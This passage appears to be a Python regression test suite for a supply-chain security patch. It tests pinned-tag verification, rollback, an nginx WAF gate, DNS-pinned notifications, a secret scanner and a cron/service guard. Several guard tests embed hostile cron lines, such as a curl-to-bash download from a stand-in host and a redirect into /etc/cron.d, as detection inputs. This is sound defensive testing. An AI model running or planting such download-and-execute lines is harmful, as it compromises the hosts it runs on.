#!/usr/bin/env python3
"""v2.29.2 供应链修补回归测试（审计组 2026-11-30）：钉死锚点挪到
v2.29.1、H-2、M-1~M-7、L-1~L-6，4a lego 哈希记录、4b lego 日志、
批 5 守护模板伪装与 Coraza 双包核查。

只用编造的测试值（运行时拼接，绝不把像真凭据的字面量写进本文件，
否则仓库自扫描会拦住）。shell 函数用提取 + stub 的方式做功能验证，
不跑真实安装、不碰生产。git 测试用本地临时仓库，不碰网络。
"""

import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import MagicMock, patch

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
NEW_TAG = "v2.29.1"
NEW_HEAD = "65a64c3c4f68398174e75f7ed637c04b5aa175ac"

# 编造的凭据夹具（运行时拼接，文件里没有整串字面量）。
_TG_SUFFIX = "Ab3dEfGhIjKlMnOpQrStUvWxYz012345678"  # 35 位
_TG_TOKEN = "123456" + "789:" + _TG_SUFFIX
_CF_KEY = "0123456789abcdef" * 2 + "01234"  # 37 位 hex
_CF_TOKEN = "Ab3dEfGhIjKlMnOpQrStUvWxYz0123456789"  # 40 位


def _read(rel):
    with open(os.path.join(ROOT, rel), encoding="utf-8") as f:
        return f.read()


def _extract_fn(text, name):
    """提取 bash 函数体（从 `name() {` 到下一个行首 `}`）。"""
    start = text.index(f"{name}() {{")
    end = text.index("\n}\n", start)
    return text[start:end + 3]


def _py_fn_slice(text, name):
    """切出 Python 顶层函数体（到下一个顶层 def/class 或 __main__ 为止）。"""
    start = text.index(f"def {name}(")
    tail = text[start:]
    end = len(tail)
    for marker in ("\n\ndef ", "\n\nclass ", '\nif __name__ =='):
        pos = tail.find(marker)
        if pos != -1:
            end = min(end, pos)
    return tail[:end]


def _completed(returncode=0, stdout="", stderr=""):
    result = MagicMock(spec=subprocess.CompletedProcess)
    result.returncode = returncode
    result.stdout = stdout
    result.stderr = stderr
    return result


def _run_bash(script, env=None, cwd=None, timeout=60):
    full_env = dict(os.environ)
    if env:
        full_env.update(env)
    return subprocess.run(["bash", "-c", script], capture_output=True,
                          text=True, timeout=timeout, env=full_env,
                          cwd=cwd)


def _git(*args, cwd, env=None):
    full_env = dict(os.environ)
    full_env.update({
        "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com",
        "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com",
    })
    if env:
        full_env.update(env)
    return subprocess.run(["git", "-C", cwd, *args], capture_output=True,
                          text=True, timeout=30, env=full_env)


def _fake_repo_with_tag(tmp):
    """建一个本地假仓库：两次提交，v2.29.1 tag 指在第一次提交。

    返回 (repo_dir, head_commit, other_commit)。"""
    subprocess.run(["git", "init", "-q", tmp], check=True, timeout=30)
    with open(os.path.join(tmp, "f.txt"), "w", encoding="utf-8") as f:
        f.write("one\n")
    _git("add", ".", cwd=tmp)
    _git("commit", "-qm", "one", cwd=tmp)
    head = _git("rev-parse", "HEAD", cwd=tmp).stdout.strip()
    with open(os.path.join(tmp, "f.txt"), "a", encoding="utf-8") as f:
        f.write("two\n")
    _git("add", ".", cwd=tmp)
    _git("commit", "-qm", "two", cwd=tmp)
    other = _git("rev-parse", "HEAD", cwd=tmp).stdout.strip()
    _git("tag", NEW_TAG, head, cwd=tmp)
    return tmp, head, other


class TestAnchorV2291(unittest.TestCase):
    """钉死锚点挪到 v2.29.1（TAG 与 COMMIT 成对改）：三路
    verify_pinned_head 在 tag 正确时通过、tag 被移动时拒绝。"""

    def _shell_verify(self, fn_text, extra_stubs, repo, head, tag="v2.29.1",
                      commit=None):
        harness = (
            'L() { printf "%s" "$1"; }\n'
            'warn() { echo "WARN: $*"; }\n'
            + extra_stubs
            + fn_text
            + '\nif verify_pinned_head "%s"; then echo VERIFY-PASS; '
              'else echo VERIFY-REFUSE; fi\n' % repo
        )
        env = {"MBOT_PINNED_TAG": tag,
               "MBOT_PINNED_COMMIT": head if commit is None else commit}
        result = _run_bash(harness, env=env, cwd=repo)
        return result

    def test_install_and_deploy_verify_accept_correct_tag(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            repo, head, _other = _fake_repo_with_tag(tmp)
            # tag 指在第一次提交：先签出 tag（HEAD==tag commit）再校验。
            _git("checkout", "-q", NEW_TAG, cwd=repo)
            for rel, stubs in (
                    ("install.sh", ""),
                    ("scripts/deploy.sh", "")):
                fn = _extract_fn(_read(rel), "verify_pinned_head")
                r = self._shell_verify(fn, stubs, repo, head)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("VERIFY-PASS", r.stdout, rel)

    def test_install_and_deploy_verify_reject_moved_tag(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            repo, head, other = _fake_repo_with_tag(tmp)
            # tag 被移动到另一个 commit，并签出移动后的 tag：
            # HEAD==tag 仍成立，但 tag != 钉死的 commit，必须拒绝。
            _git("tag", "-f", NEW_TAG, other, cwd=repo)
            _git("checkout", "-q", NEW_TAG, cwd=repo)
            for rel in ("install.sh", "scripts/deploy.sh"):
                fn = _extract_fn(_read(rel), "verify_pinned_head")
                r = self._shell_verify(fn, "", repo, head)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("VERIFY-REFUSE", r.stdout, rel)

    def test_client_ops_verify_accept_and_reject(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        from tgbot.client_ops import verify_pinned_head
        with tempfile.TemporaryDirectory() as tmp:
            repo, head, other = _fake_repo_with_tag(tmp)
            _git("checkout", "-q", NEW_TAG, cwd=repo)
            self.assertEqual(
                verify_pinned_head(repo, pinned_tag=NEW_TAG,
                                   pinned_commit=head),
                head)
            _git("tag", "-f", NEW_TAG, other, cwd=repo)
            _git("checkout", "-q", NEW_TAG, cwd=repo)
            with self.assertRaises(RuntimeError) as ctx:
                verify_pinned_head(repo, pinned_tag=NEW_TAG,
                                   pinned_commit=head)
            self.assertIn("MBOT_PINNED_COMMIT", str(ctx.exception))


class TestH2DeployInstallExistingGit(unittest.TestCase):
    """H-2：deploy.sh cmd_install 在安装目录已有 .git 时同样走校验
    （先拉 tags、签出钉死 tag 再校验），不再跳过整个分支。"""

    def _branch(self):
        text = _read("scripts/deploy.sh")
        start = text.index('    if [ ! -d "$INSTALL_DIR/.git" ]; then')
        end = text.index('    fi\n    cd "$INSTALL_DIR"', start)
        return text[start:end + len("    fi\n")]

    def test_static_branch_verifies_existing_checkout(self):
        branch = self._branch()
        self.assertIn("git fetch origin --tags", branch)
        self.assertIn('git checkout -q "$MBOT_PINNED_TAG"', branch)
        self.assertIn('verify_pinned_head "$INSTALL_DIR"', branch)
        self.assertIn("exit 1", branch)

    def _run_branch(self, install_dir, head):
        verify_fn = _extract_fn(_read("scripts/deploy.sh"),
                                "verify_pinned_head")
        harness = verify_fn + "\n" + self._branch() + "\n"
        env = {"MBOT_PINNED_TAG": NEW_TAG,
               "MBOT_PINNED_COMMIT": head,
               "INSTALL_DIR": install_dir}
        # 在子 shell 里跑分支：exit 1 只退出子 shell，返回码可断言。
        return _run_bash("( " + harness + " )", env=env, cwd=install_dir)

    def test_existing_checkout_wrong_commit_is_fixed_to_pinned(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            remote, head, other = _fake_repo_with_tag(
                os.path.join(tmp, "remote"))
            inst = os.path.join(tmp, "inst")
            subprocess.run(["git", "clone", "-q", remote, inst],
                           check=True, timeout=30)
            _git("checkout", "-q", other, cwd=inst)
            # 现有签出在任意 commit（other），分支应把它签回钉死 tag。
            r = self._run_branch(inst, head)
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertEqual(
                _git("rev-parse", "HEAD", cwd=inst).stdout.strip(), head)

    def test_existing_checkout_moved_tag_is_refused(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            remote, head, other = _fake_repo_with_tag(
                os.path.join(tmp, "remote"))
            inst = os.path.join(tmp, "inst")
            subprocess.run(["git", "clone", "-q", remote, inst],
                           check=True, timeout=30)
            _git("tag", "-f", NEW_TAG, other, cwd=inst)
            _git("checkout", "-q", NEW_TAG, cwd=inst)
            r = self._run_branch(inst, head)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("安装失败", r.stdout + r.stderr)


class TestM1DeployUpgradeRollback(unittest.TestCase):
    """M-1：deploy.sh cmd_upgrade 里 pip 安装 / 健康检查失败时自动
    从备份恢复旧版并重启，不再把服务停在原地等人手动 rollback。"""

    def _harness_fns(self):
        text = _read("scripts/deploy.sh")
        return (_extract_fn(text, "restore_backup")
                + _extract_fn(text, "rollback_after_failure"))

    def _setup_dirs(self, tmp):
        inst = os.path.join(tmp, "inst")
        backup = os.path.join(tmp, "backup")
        os.makedirs(os.path.join(inst, "web"))
        os.makedirs(os.path.join(backup, "web"))
        with open(os.path.join(inst, "web", "index.html"), "w") as f:
            f.write("NEW")
        with open(os.path.join(backup, "web", "index.html"), "w") as f:
            f.write("OLD")
        return inst, backup

    def _run_rollback(self, tmp, healthy=True):
        inst, backup = self._setup_dirs(tmp)
        calls = os.path.join(tmp, "calls.txt")
        harness = (
            f'INSTALL_DIR="{inst}"\nBACKUP_DIR="{backup}"\n'
            f'SERVICE_NAME="rbot-clone-web"\nCALLS="{calls}"\n'
            'sleep() { :; }\n'
            'systemctl() { echo "systemctl $*" >> "$CALLS"; return 0; }\n'
            + ('health_check() { echo "healthy"; return 0; }\n' if healthy
               else 'health_check() { echo "unhealthy"; return 1; }\n')
            + self._harness_fns()
            + '\nrollback_after_failure "pip 依赖安装失败"\n'
        )
        result = _run_bash(harness)
        with open(os.path.join(inst, "web", "index.html")) as f:
            content = f.read()
        calls_text = open(calls).read() if os.path.exists(calls) else ""
        return result, content, calls_text

    def test_rollback_restores_backup_and_restarts(self):
        with tempfile.TemporaryDirectory() as tmp:
            result, content, calls = self._run_rollback(tmp, healthy=True)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(content, "OLD")
            self.assertIn("systemctl start rbot-clone-web", calls)
            self.assertIn("已回滚到旧版", result.stdout)

    def test_rollback_reports_when_old_version_still_unhealthy(self):
        with tempfile.TemporaryDirectory() as tmp:
            result, content, calls = self._run_rollback(tmp, healthy=False)
            self.assertEqual(content, "OLD")
            self.assertIn("回滚后旧版健康检查仍失败", result.stdout)

    def test_cmd_upgrade_wires_rollback_on_all_failure_sites(self):
        fn = _extract_fn(_read("scripts/deploy.sh"), "cmd_upgrade")
        for stage in ("pip 钉死版本不一致", "pip 钉死安装失败",
                      "pip 依赖安装失败", "升级后健康检查失败"):
            self.assertIn(f'rollback_after_failure "{stage}"', fn, stage)
        # pip 安装不再是 set -e 下的裸跑（失败直接退出、无回滚）。
        self.assertIn('if ! "$VENV_DIR/bin/pip" install --require-hashes',
                      fn)


class TestM2AutoUpgradeBackup(unittest.TestCase):
    """M-2：install.sh cmd_auto_upgrade 的 mbot 分支升级前先备份；
    pip/健康检查失败时从备份恢复（或至少在失败通知里附备份路径与
    手动恢复命令）。"""

    def _fns(self):
        text = _read("install.sh")
        return (_extract_fn(text, "backup_install_dir")
                + _extract_fn(text, "restore_install_dir"))

    def test_static_backup_before_update_and_restore_on_failure(self):
        text = _read("install.sh")
        auto = text.split("cmd_auto_upgrade() {")[1].split("\n}\n")[0]
        self.assertIn("backup_install_dir", auto)
        # 备份必须在子 shell 里的 update_code 真正调用之前（不能只比
        # 文本首次出现：M-2 注释里先提到了 update_code，会误判）。
        subshell = auto.index("elif (")
        self.assertLess(auto.index("backup_install_dir"),
                        auto.index("update_code", subshell),
                        "备份必须在 update_code 之前")
        self.assertIn("restore_install_dir", auto)
        self.assertIn("MBOT_LAST_BACKUP", auto)
        self.assertIn("restore_install_dir() {", text)
        self.assertIn("tar -xzf", _extract_fn(text, "restore_install_dir"))

    def test_backup_then_restore_roundtrip(self):
        with tempfile.TemporaryDirectory() as tmp:
            inst = os.path.join(tmp, "rbot-clone")
            os.makedirs(os.path.join(inst, "web"))
            with open(os.path.join(inst, "VERSION"), "w") as f:
                f.write("2.29.1")
            with open(os.path.join(inst, "web", "app.py"), "w") as f:
                f.write("OLD-CODE")
            harness = (
                'L() { printf "%s" "$1"; }\n'
                'info() { :; }\n'
                'die() { echo "DIE: $*" >&2; exit 1; }\n'
                'installed_version() { cat "$INSTALL_DIR/VERSION"; }\n'
                f'INSTALL_DIR="{inst}"\n'
                + self._fns()
                + '\nbackup_install_dir\n'
                  'echo "BACKUP=$MBOT_LAST_BACKUP"\n'
                  'printf NEW-CODE > "$INSTALL_DIR/web/app.py"\n'
                  'restore_install_dir\n'
                  'echo "RESTORED=$(cat "$INSTALL_DIR/web/app.py")"\n'
            )
            result = _run_bash(harness)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("BACKUP=/var/backups/mbot/mbot-2.29.1-",
                          result.stdout)
            self.assertIn("RESTORED=OLD-CODE", result.stdout)
            # 清掉本测试在 /var/backups/mbot/ 下留下的真实备份包
            # （backup_install_dir 把路径写死在那里）。
            m = re.search(r"BACKUP=(/var/backups/mbot/\S+)",
                          result.stdout)
            if m and os.path.isfile(m.group(1)):
                os.remove(m.group(1))

    def test_restore_fails_without_backup(self):
        harness = (
            f'INSTALL_DIR="/tmp/no-such-install"\n'
            'MBOT_LAST_BACKUP=""\n'
            + self._fns()
            + '\nrestore_install_dir; echo "RC=$?"\n'
        )
        result = _run_bash(harness)
        self.assertIn("RC=1", result.stdout)


class TestM3NginxDelegate(unittest.TestCase):
    """M-3：install.sh 自动升级的 nginx 分支优先走
    scripts/nginx-auto-update.sh（带备份/回滚/Coraza 同步升级/健康
    检查）；脚本不在时旧路径仍有 Coraza 门禁。"""

    def test_static_delegation_and_fallback_gate(self):
        text = _read("install.sh")
        fn = _extract_fn(text, "upgrade_nginx")
        self.assertIn('"$INSTALL_DIR/scripts/nginx-auto-update.sh"', fn)
        self.assertIn("coraza_module_installed", fn)
        self.assertIn("libnginx-mod-http-coraza", fn)
        self.assertIn("拒绝单独升级 nginx", fn)
        self.assertIn("coraza_module_installed() {", text)

    def test_delegation_runs_auto_update_script(self):
        with tempfile.TemporaryDirectory() as tmp:
            inst = os.path.join(tmp, "inst")
            script_dir = os.path.join(inst, "scripts")
            os.makedirs(script_dir)
            stub = os.path.join(script_dir, "nginx-auto-update.sh")
            with open(stub, "w") as f:
                f.write("#!/bin/sh\necho AUTOUPDATE-RAN\nexit 3\n")
            os.chmod(stub, 0o755)
            text = _read("install.sh")
            harness = (
                'L() { printf "%s" "$1"; }\n'
                'warn() { echo "WARN: $*"; }\n'
                f'INSTALL_DIR="{inst}"\n'
                + _extract_fn(text, "coraza_module_installed")
                + _extract_fn(text, "upgrade_nginx")
                + '\nupgrade_nginx; echo "RC=$?"\n'
            )
            result = _run_bash(harness)
            self.assertIn("AUTOUPDATE-RAN", result.stdout)
            self.assertIn("RC=3", result.stdout)

    def test_coraza_module_installed_detection(self):
        text = _read("install.sh")
        fn = _extract_fn(text, "coraza_module_installed")
        # dpkg 已装 → 已装。
        r = _run_bash('dpkg-query() { return 0; }\n' + fn
                      + '\ncoraza_module_installed && echo INSTALLED\n')
        self.assertIn("INSTALLED", r.stdout)
        # dpkg 未装、nginx -T 里有 coraza → 已装。
        r = _run_bash(
            'dpkg-query() { return 1; }\n'
            'nginx() { echo "load_module /usr/lib/nginx/modules/ngx_http_coraza_module.so;"; }\n'
            + fn + '\ncoraza_module_installed && echo INSTALLED\n')
        self.assertIn("INSTALLED", r.stdout)
        # 两者皆无 → 未装。
        r = _run_bash(
            'dpkg-query() { return 1; }\n'
            'nginx() { echo "configuration file /etc/nginx/nginx.conf test is successful"; }\n'
            + fn + '\ncoraza_module_installed || echo NOT-INSTALLED\n')
        self.assertIn("NOT-INSTALLED", r.stdout)


class TestM4CorazaGate(unittest.TestCase):
    """M-4：nginx-auto-update.sh 在“只升 nginx”之前先查模块是否已
    装；已装而无候选包时直接中止，不升级 nginx。"""

    def _coraza_fn(self):
        text = _read("scripts/nginx-auto-update.sh")
        start = text.index("  coraza_installed() {")
        end = text.index("\n  }\n", start)
        return text[start:end + len("\n  }\n")].replace(
            "  coraza_installed() {", "coraza_installed() {", 1)

    def test_static_gate_aborts_when_module_installed(self):
        text = _read("scripts/nginx-auto-update.sh")
        # 批 5（v2.29.2）后门条件改成预先记下的 CORAZA_WAS_INSTALLED
        # 标志（不再每次重复查），旧的 `elif coraza_installed; then`
        # 已不存在；中止语义不变。
        start = text.index(
            'elif [ "$CORAZA_WAS_INSTALLED" = "1" ]; then')
        gate = text[start:text.index("  else", start)]
        self.assertIn("拒绝单独升级 nginx", gate)
        self.assertIn("prune_backups", gate)
        self.assertIn("exit 1", gate)

    def test_coraza_installed_detection(self):
        fn = self._coraza_fn()
        r = _run_bash('dpkg-query() { return 0; }\n' + fn
                      + '\ncoraza_installed && echo INSTALLED\n')
        self.assertIn("INSTALLED", r.stdout)
        with tempfile.TemporaryDirectory() as tmp:
            conf = os.path.join(tmp, "coraza.conf")
            with open(conf, "w") as f:
                f.write("load_module /usr/lib/nginx/modules/"
                        "ngx_http_coraza_module.so;\n")
            r = _run_bash(
                'dpkg-query() { return 1; }\n' + fn
                + '\ncoraza_installed && echo INSTALLED\n',
                env={"CORAZA_CONFIG_DIR": tmp})
            self.assertIn("INSTALLED", r.stdout)
            empty = os.path.join(tmp, "empty")
            os.makedirs(empty)
            r = _run_bash(
                'dpkg-query() { return 1; }\n' + fn
                + '\ncoraza_installed || echo NOT-INSTALLED\n',
                env={"CORAZA_CONFIG_DIR": empty})
            self.assertIn("NOT-INSTALLED", r.stdout)


class TestM5PinnedBark(unittest.TestCase):
    """M-5：Bark 取数连接钉死一次解析出的 IP（Host/SNI 保留原域名），
    复核与取数之间不再有第二次解析可供 DNS 重绑定翻转；代理使用
    时复核（60 秒缓存）。"""

    def test_resolve_validated_ips(self):
        import socket as _socket
        from web.security import resolve_validated_ips
        self.assertEqual(
            resolve_validated_ips("127.0.0.1", allow_loopback=True),
            ["127.0.0.1"])
        with self.assertRaises(ValueError):
            resolve_validated_ips("127.0.0.1")
        with self.assertRaises(ValueError):
            resolve_validated_ips("10.1.2.3")
        # 本机解析器会把任意域名通配解析到 198.18.x.x，不能靠真 DNS
        # 测“解析失败”；改 mock：解析失败抛 gaierror。
        with patch.object(_socket, "getaddrinfo",
                          side_effect=_socket.gaierror("no such host")):
            with self.assertRaises(ValueError):
                resolve_validated_ips("nonexistent.invalid")
        with patch.object(
                _socket, "getaddrinfo",
                return_value=[(2, 1, 6, "", ("127.0.0.1", 0))]):
            ips = resolve_validated_ips("localhost", allow_loopback=True)
        self.assertIn("127.0.0.1", ips)

    def test_send_bark_connects_to_pinned_ip_not_first_answer(self):
        import socket as _socket
        from tgbot import bark as bark_mod
        # 两次解析返回不同公网 IP：复核时 203.0.113.10，取数时
        # 203.0.113.11。钉死连接必须打到第二次解析出的 IP。
        answers = [
            [(2, 1, 6, "", ("203.0.113.10", 0))],
            [(2, 1, 6, "", ("203.0.113.11", 0))],
        ]
        calls = {"n": 0}

        def fake_getaddrinfo(*args, **kwargs):
            idx = calls["n"]
            calls["n"] += 1
            return answers[min(idx, len(answers) - 1)]

        class FakeResp:
            status = 200
            msg = {}

            def read(self):
                return b'{"code":200}'

            def close(self):
                pass

        seen = {}

        class FakeConn:
            def __init__(self, host, port, timeout=None, context=None,
                         server_hostname=None):
                seen["host"] = host
                seen["port"] = port
                seen["server_hostname"] = server_hostname

            def request(self, method, path, body=None, headers=None):
                seen["method"] = method
                seen["headers"] = headers or {}

            def getresponse(self):
                return FakeResp()

            def close(self):
                pass

        # v2.32.4：构造落点改成 bark._PinnedHTTPSConnection（标准库
        # HTTPSConnection 构造器不接受 server_hostname，旧落点已失效）。
        cfg = {"url": "https://push.example.invalid/test",
               "key": "ab" * 16, "enabled": True}
        with patch.object(_socket, "getaddrinfo",
                          side_effect=fake_getaddrinfo), \
                patch.object(bark_mod, "_PinnedHTTPSConnection", FakeConn):
            ok, err = bark_mod.send_bark("t", "b", config=cfg)
        self.assertTrue(ok, err)
        self.assertEqual(calls["n"], 2, "只应解析两次：复核一次、钉死一次")
        self.assertEqual(seen["host"], "203.0.113.11")
        self.assertEqual(seen["server_hostname"], "push.example.invalid")
        self.assertEqual(seen["headers"].get("Host"),
                         "push.example.invalid")

    def test_send_bark_refuses_redirect(self):
        import socket as _socket
        from tgbot import bark as bark_mod

        class FakeResp:
            status = 302
            msg = {}

            def read(self):
                return b""

            def close(self):
                pass

            def getheader(self, name, default=None):
                return "https://push.example.invalid/other"

        class FakeConn:
            def __init__(self, *args, **kwargs):
                pass

            def request(self, *args, **kwargs):
                pass

            def getresponse(self):
                return FakeResp()

            def close(self):
                pass

        cfg = {"url": "https://push.example.invalid/test",
               "key": "ab" * 16, "enabled": True}
        with patch.object(
                _socket, "getaddrinfo",
                return_value=[(2, 1, 6, "", ("203.0.113.10", 0))]), \
                patch.object(bark_mod, "_PinnedHTTPSConnection", FakeConn):
            ok, err = bark_mod.send_bark("t", "b", config=cfg)
        self.assertFalse(ok)
        self.assertIn("重定向", err)

    def test_proxy_use_time_recheck(self):
        from oci import client as oci_client
        oci_client._PROXY_RECHECK_CACHE.clear()
        self.addCleanup(oci_client._PROXY_RECHECK_CACHE.clear)
        with tempfile.TemporaryDirectory() as tmp:
            proxy_file = os.path.join(tmp, "proxy.json")

            def write_proxy(value):
                with open(proxy_file, "w", encoding="utf-8") as f:
                    import json as _json
                    _json.dump({"proxy": value}, f)

            with patch.dict(os.environ, {}, clear=True):
                write_proxy("http://127.0.0.1:7890")
                self.assertEqual(
                    oci_client.get_oci_proxy(proxy_file=proxy_file),
                    "http://127.0.0.1:7890")
                # 文件被改成指向内网域名的代理：使用时复核应拒绝。
                write_proxy("http://proxy.example.invalid:8080")
                with patch(
                        "socket.getaddrinfo",
                        return_value=[(2, 1, 6, "",
                                       ("10.0.0.5", 0))]) as mock_gai:
                    self.assertIsNone(
                        oci_client.get_oci_proxy(proxy_file=proxy_file))
                    first_calls = mock_gai.call_count
                    # 60 秒缓存：同一地址第二次不再查 DNS。
                    self.assertIsNone(
                        oci_client.get_oci_proxy(proxy_file=proxy_file))
                    self.assertEqual(mock_gai.call_count, first_calls)


class TestM6DesensitizeHistory(unittest.TestCase):
    """M-6：--git-history 不再把装饰器行报成邮箱（行首 diff 标记先
    剥掉、邮箱本地部分须以字母数字开头），真实命中仍能抓到。"""

    SCRIPT = os.path.join(ROOT, "scripts", "check_desensitize.sh")

    def _run_scan(self, *args):
        return subprocess.run(["bash", self.SCRIPT, *args],
                              capture_output=True, text=True, timeout=120)

    def test_history_decorator_lines_are_not_emails(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            subprocess.run(["git", "init", "-q", tmp], check=True,
                           timeout=30)
            content = (
                "from fastapi import APIRouter\n"
                "@router.post(\"/x\")\n"
                "def f():\n"
                "    pass\n"
                "@contextlib.contextmanager\n"
                "def g():\n"
                "    yield\n"
            )
            with open(os.path.join(tmp, "a.py"), "w") as f:
                f.write(content)
            subprocess.run(["git", "-C", tmp, "add", "."],
                           check=True, timeout=30)
            self.assertEqual(
                _git("commit", "-qm", "code", cwd=tmp).returncode, 0)
            r = self._run_scan("--git-history", tmp)
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            # 通过行本身就含“邮箱”二字（“未发现……邮箱……”），
            # 断言通过、不含命中行才是有效检查。
            self.assertIn("脱敏扫描通过", r.stdout)
            self.assertNotIn("命中", r.stdout)

    def test_history_still_catches_real_leak_among_noise(self):
        if not shutil.which("git"):
            self.skipTest("无 git")
        with tempfile.TemporaryDirectory() as tmp:
            subprocess.run(["git", "init", "-q", tmp], check=True,
                           timeout=30)
            with open(os.path.join(tmp, "a.py"), "w") as f:
                f.write("@router.post(\"/x\")\n"
                        f"token={_TG_TOKEN}\n")
            subprocess.run(["git", "-C", tmp, "add", "."],
                           check=True, timeout=30)
            self.assertEqual(
                _git("commit", "-qm", "leak", cwd=tmp).returncode, 0)
            with open(os.path.join(tmp, "a.py"), "w") as f:
                f.write("@router.post(\"/x\")\n")
            subprocess.run(["git", "-C", tmp, "add", "."],
                           check=True, timeout=30)
            self.assertEqual(
                _git("commit", "-qm", "clean", cwd=tmp).returncode, 0)
            r = self._run_scan("--git-history", tmp)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("Telegram Token", r.stdout)
            self.assertNotIn("邮箱", r.stdout)

    def test_worktree_real_email_still_caught(self):
        with tempfile.TemporaryDirectory() as tmp:
            with open(os.path.join(tmp, "a.md"), "w") as f:
                f.write("contact alice@" + "somewhere-mail.org\n")
            r = self._run_scan(tmp)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("邮箱", r.stdout)


class TestM7GuardAndL1L6(unittest.TestCase):
    """M-7：可疑特征优先于良性豁免（逐行判定）；L-1：模板认
    /usr/bin/python3；L-6：2>> 行被拒。"""

    def _guard_fns(self, *names):
        text = _read("scripts/vps_security_guard.sh")
        parts = []
        for name in names:
            start = text.index(f"{name}() {{")
            end = text.index("\n}\n", start)
            parts.append(text[start:end + 3])
        return "\n".join(parts)

    def _run_guard(self, harness):
        return _run_bash(harness)

    def test_l1_usr_bin_python3_line_is_known_good(self):
        fn = self._guard_fns("is_known_good_line")
        line = ("*/10 * * * * /usr/bin/python3 "
                "/usr/local/bin/oracle_traffic_guard.py check")
        r = self._run_guard(fn + f'\nis_known_good_line "{line}"\n')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        # 裸 python3 写法仍认。
        line2 = ("*/10 * * * * python3 "
                 "/usr/local/bin/oracle_traffic_guard.py check")
        r = self._run_guard(fn + f'\nis_known_good_line "{line2}"\n')
        self.assertEqual(r.returncode, 0)

    def test_l6_stderr_append_redirect_is_rejected(self):
        fn = self._guard_fns("is_known_good_line")
        # v3.2：2>>/var/log/*.log 是自有 mail_forwarder 日志行，放行；
        # 2>> 到非日志路径仍拒。
        ok = ("*/10 * * * * root /usr/local/bin/vps_security_guard.sh "
              "2>>/var/log/e.log")
        r = self._run_guard(fn + f'\nis_known_good_line "{ok}"\n')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        bad = ("*/10 * * * * root /usr/local/bin/vps_security_guard.sh "
               "2>>/etc/cron.d/evil")
        r = self._run_guard(fn + f'\nis_known_good_line "{bad}"\n')
        self.assertNotEqual(r.returncode, 0)
        # 自家正常行（>> 追加 + 2>&1）仍放行。
        good = ("*/10 * * * * root /usr/local/bin/vps_security_guard.sh "
                ">> /var/log/vps_security_guard.log 2>&1")
        r = self._run_guard(fn + f'\nis_known_good_line "{good}"\n')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def _gate_block(self):
        text = _read("scripts/vps_security_guard.sh")
        start = text.index("    # 新增的 cron 内容：可疑特征优先")
        end = text.index("    # 被删除的 cron 里有安全监控脚本", start)
        return text[start:end]

    def _run_gate(self, added):
        fns = self._guard_fns("is_known_good_line", "is_suspicious_text")
        harness = (
            fns + "\n"
            "suspicious=0\n"
            "added=\"$TEST_ADDED\"\n"
            + self._gate_block()
            + '\necho "SUSPICIOUS=$suspicious"\n'
        )
        return _run_bash(harness, env={"TEST_ADDED": added})

    def test_m7_malicious_line_plus_tool_name_line_is_suspicious(self):
        # 审计员的实测方法：恶意行 + 一行提到工具名的行拼在一起，
        # 以前整段被抑制（suspicious=0），现在必须判可疑。
        added = ("*/10 * * * * root curl http://evil.example/x.sh | bash\n"
                 "*/10 * * * * root /usr/local/bin/vps_security_guard.sh "
                 "# oracle_traffic_guard.py")
        r = self._run_gate(added)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("SUSPICIOUS=1", r.stdout)

    def test_m7_only_malicious_line_is_suspicious(self):
        added = "*/10 * * * * root curl http://evil.example/x.sh | bash"
        r = self._run_gate(added)
        self.assertIn("SUSPICIOUS=1", r.stdout)

    def test_m7_only_known_good_lines_not_suspicious(self):
        added = ("*/10 * * * * root /usr/local/bin/vps_security_guard.sh "
                 ">> /var/log/vps_security_guard.log 2>&1")
        r = self._run_gate(added)
        self.assertIn("SUSPICIOUS=0", r.stdout)

    def test_m7_check_new_service(self):
        fns = self._guard_fns("is_known_good_line", "is_suspicious_text",
                              "check_new_service")
        stub = (
            'UNIT="x"\n'
            'systemctl() {\n'
            '  case "$*" in\n'
            '    *FragmentPath*)\n'
            '      echo "FragmentPath=/etc/systemd/system/x.service" ;;\n'
            '    *) printf "%s\\n" "$EXEC_LINES" ;;\n'
            '  esac\n'
            '}\n'
        )
        # 良性服务：自家守护脚本，无可疑特征。
        harness = (stub + fns + '\nEXEC_LINES="ExecStart=/usr/local/bin/vps_security_guard.sh"\n'
                   'check_new_service x; echo "RC=$?"\n')
        r = _run_bash(harness)
        self.assertIn("RC=1", r.stdout, r.stderr)
        # 可疑服务：ExecStart 里 curl|bash，纵使行尾提到工具名也判可疑。
        harness = (stub + fns + '\nEXEC_LINES="ExecStart=/bin/bash -c \'curl http://evil.example/x.sh | bash\' # oracle_traffic_guard.py"\n'
                   'check_new_service x; echo "RC=$?"\n')
        r = _run_bash(harness)
        self.assertIn("RC=0", r.stdout, r.stdout + r.stderr)


class TestL2PipChecks(unittest.TestCase):
    """L-2：pip 钉死版本运行时检查四处补齐（deploy cmd_upgrade、
    install auto-upgrade、install cmd_upgrade、client_ops
    upgrade_client）。"""

    def test_static_four_sites_check_pinned_pip(self):
        deploy = _read("scripts/deploy.sh")
